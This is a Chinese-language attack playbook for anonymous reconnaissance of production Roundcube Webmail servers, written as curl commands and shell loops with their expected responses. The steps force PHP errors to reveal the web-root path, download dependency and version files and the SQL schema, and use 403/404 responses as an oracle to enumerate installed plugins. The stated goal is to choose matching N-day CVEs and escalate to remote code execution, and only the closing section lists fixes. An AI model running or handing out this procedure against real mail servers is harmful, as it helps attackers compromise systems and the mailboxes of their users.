# Roundcube Webmail 生产站点未认证资产泄露取证手册

适用：任何 Roundcube Webmail（1.5/1.6 线）生产实例，文档根下保留了源码目录、vendor、SQL、
CHANGELOG 与模板，且 PHP `display_errors` 未关。**结论只到信息面**：拿到精确版本 +
依赖版本矩阵 + 插件清单 + web 根绝对路径，能否升级为 RCE 取决于这些前提命中哪些 N-day。

## 0. 前置与通道

- 零账号、零 Cookie、零 Authorization，匿名可达即可。
- 必须直连源站：`curl --noproxy '*'`。走本地/平台代理会被改写或 TLS 中断，得到假阴性。
- 逐条用 `-D -`（或 `-w '%{http_code} %{size_download}'`）记录状态码与字节数，字节数是判据。

```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
T=https://<TARGET>
C="curl -sS --noproxy '*' -k -A $UA"
```

## 1. web 根绝对路径（主判据：include 链断裂 + display_errors=On）

直接 GET 会被 PHP 执行但不该被单独访问的 include 文件，触发 Warning/Fatal，报错里带绝对路径：

```bash
$C "$T/program/include/iniset.php"        # 期望 200 + Warning: require_once(...) failed ... in <b>/www/wwwroot/<站点>/program/include/iniset.php</b> on line <b>78</b>
$C "$T/config/defaults.inc.php"           # 期望 200 + Use of undefined constant RCUBE_INSTALL_PATH ... in <b>/www/wwwroot/<站点>/config/defaults.inc.php</b> on line <b>545</b>
$C "$T/program/include/rcmail.php"        # 期望 200 + Uncaught Error: Class 'rcube' not found in /www/wwwroot/<站点>/program/include/rcmail.php:29
$C "$T/plugins/<plugin>/<plugin>.php"     # 期望 200 + Uncaught Error: Class 'rcube_plugin' not found in .../plugins/<plugin>/<plugin>.php:28
```

判据：状态码 200 且响应体含 `in <b>/...` / `in /...` 的绝对路径。
这两个事实同时成立才有价值：**display_errors 未关**（生产配置失误）+ **include 相对路径断裂**
（说明该目录被直接暴露为静态可达）。绝对路径是 file path validation、日志投毒、
PHP session 文件路径构造、模板缓存写入等后续路线的前提。

## 2. 依赖矩阵与精确版本（N-day 选型从"猜"变"前提已知"）

```bash
$C -o cl.json  -w '%{http_code} %{size_download}\n' "$T/composer.lock"
$C -o inst.json -w '%{http_code} %{size_download}\n' "$T/vendor/composer/installed.json"
$C -o CH.md    -w '%{http_code} %{size_download}\n' "$T/CHANGELOG.md"
$C -o login.html -w '%{http_code} %{size_download}\n' "$T/"      # 登录页 rcmail.set_env 里的 rcversion:10611 == 1.6.11

python3 - <<'EOF'
import json
d = json.load(open('cl.json'))
print(d.get('content-hash'))
for p in d['packages']:
    print(p['name'], p['version'])
EOF
```

判据（实测样例，Roundcube 1.6.11）：`composer.lock` 200 / ~56.8KB，含
`content-hash` 与 `packages[]`（bacon/bacon-qr-code 2.0.8、guzzlehttp/guzzle 7.8.1、
guzzlehttp/psr7 2.6.2、masterminds/html5 2.7.6、pear/mail_mime 1.10.12、pear/net_smtp 1.10.1、
pear/net_sieve 1.4.7、pear/crypt_gpg 1.6.9、kolab/net_ldap3 v1.1.5 …）；
`vendor/composer/installed.json` 200 / ~59.8KB；`CHANGELOG.md` 200 / ~217KB，
首个 `## Release x.y.z` 即精确版本，与登录页 `rcversion` 数值互证。

用法：拿精确版本去比对该版本之后各补丁版本的 changelog，反推缺口 → 只对**已装插件**对应的
CVE 投预算（插件清单见第 4 步）。

## 3. 库表结构与模板源码

```bash
$C "$T/SQL/mysql.initial.sql"                          # 期望 200 / ~9.8KB
$C "$T/skins/elastic/templates/login.html"             # 期望 200 / ~1.2KB
```

`mysql.initial.sql` 给出 `session(sess_id,changed,ip,vars)`、
`users(user_id,username,mail_host,created,last_login,failed_login,failed_login_counter,language,preferences)`、
`cache*/cache_shared/cache_index` —— 是 SQL 注入利用、会话伪造、失败计数绕过的 schema 依据。

## 4. 插件存在性 oracle（403 = 目录存在 / 404 = 不存在）

Roundcube 的 `plugins/<name>/` 里有 PHP 文件但无 index，nginx 对"目录存在但禁止列目录"
回 403，对不存在的回 404。**必须先用随机名做阴性对照**，否则会把全站 403 当命中。

```bash
$C -o /dev/null -w 'control %{http_code}\n' "$T/plugins/zzznotaplugin43108/"   # 期望 404
for p in virtuser_query managesieve password markasjunk archive zipdownload enigma \
         newmail_notifier emoticons vcard_attachments identity_select show_additional_headers; do
  printf '%-26s %s\n' "$p" "$($C -o /dev/null -w '%{http_code}' "$T/plugins/$p/")"
done
```

判据：403 = 已安装（实测该型实例 12 个全中），404 = 未安装。价值在于把 CVE 筛选从
"版本区间猜"变成"**前提组件在位**"：如 virtuser_query 在位 → virtuser_query 线 SQL 注入类
（<1.6.16）、password 插件在位 → password 插件旧口令类型混淆类（<1.6.14）等，按
"版本 + 插件同时命中"排序，不要盲投。

## 5. 关键阴性（防止把结论吹成配置源码泄露）

```bash
$C -o /dev/null -w 'config %{http_code} %{size_download}\n' "$T/config/config.inc.php"   # 期望 200 0
for p in config/config.inc.php.bak config/config.inc.php~ config/config.inc.php.dist .env \
         config/ logs/ temp/ program/ .git/HEAD; do
  printf '%-32s %s\n' "$p" "$($C -o /dev/null -w '%{http_code}' "$T/$p")"
done
```

- `/config/config.inc.php` → **200 且 Content-Length 0**：文件存在、被 PHP 执行、无输出
  ⇒ DB 口令 / SMTP 口令 / IMAP 后端地址**未泄露**。同类 200/0B：`config/mimetypes.php`、
  `program/lib/Roundcube/rcube_washtml.php`、`vendor/autoload.php`。
- `*.bak|~|.dist`、`.env` → 404；`config/ logs/ temp/ program/` 目录列表 → 403；`.git/HEAD` → 404。
- **若 `/config/config.inc.php` 返回非零字节的 PHP 源码，本条立刻升级为 critical（凭据已泄）**。

## 6. 常见失败原因

| 现象 | 原因 | 处置 |
|---|---|---|
| 全部 000 / TLS unexpected EOF / "200 Connection Established" | 走了本地或平台代理 | 加 `--noproxy '*'`，或显式钉源站 IP |
| `/program/include/iniset.php` 回空白或 404 | 文档根不是站点根，或该目录被 nginx deny | 换 `/config/defaults.inc.php`、`/program/include/rcmail.php` 试；仍 404 说明源码目录未暴露 |
| 所有 `/plugins/x/` 都 403 | 站点统一 403 兜底（不是 oracle） | 必做随机名对照，命中 404 才有区分度 |
| `composer.lock` 404 但 `vendor/` 可达 | 部署时删了 lock | 用 `vendor/composer/installed.json` 取清单 |
| 拿到版本但打不动 | 缺口只在未安装插件上 | 以第 4 步的插件清单为准，只投在位组件的 CVE |

## 7. 修复面（写报告用）

production 关 `display_errors`；nginx 拒绝 `composer.json|composer.lock`、`vendor/`、`SQL/`、
`CHANGELOG.md`、`INSTALL`、`UPGRADING`、`skins/*/templates/`、`installer/`；
并 block `/plugins/<name>/` 的直接目录访问（只允许框架内部 include）。